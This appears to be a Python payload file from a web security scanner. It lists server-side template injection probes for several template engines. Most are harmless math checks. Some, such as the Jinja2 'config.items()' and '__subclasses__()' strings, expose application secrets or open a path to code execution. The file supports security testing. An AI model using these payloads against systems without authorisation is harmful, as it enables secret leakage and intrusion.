# payloads/ssti.py
"""
Server-Side Template Injection across Jinja2, Twig, Velocity, Freemarker, Smarty, Thymeleaf.
Non-destructive, focuses on math/string evaluation or harmless object access.
"""

ssti_payloads = [
    # Generic math to detect evaluation
    "{{7*7}}",
    "{{1337*1}}",
    "${7*7}",
    "#{7*7}",

    # Jinja2 / Flask
    "{{ namespace.__class__ }}",
    "{{ request.__class__ }}",
    "{{ config.items() }}",
    "{{ self.__class__.__mro__[1].__subclasses__() }}",

    # Twig (PHP)
    "{{7*7}}",
    "{{app.request}}",
    "{{_self}}",

    # Velocity (Java)
    "$class.inspect",
    "#set($x=7*7) $x",

    # Freemarker (Java)
    "${7*7}",
    "${.vars}",
    "${''.getClass()}",
    "${this.class}",

    # Smarty (PHP)
    "{$smarty.now}",
    "{* comment *}{php}echo 7*7;{/php}",

    # Thymeleaf (Java)
    "${T(java.lang.Math).abs(-7)}",
]
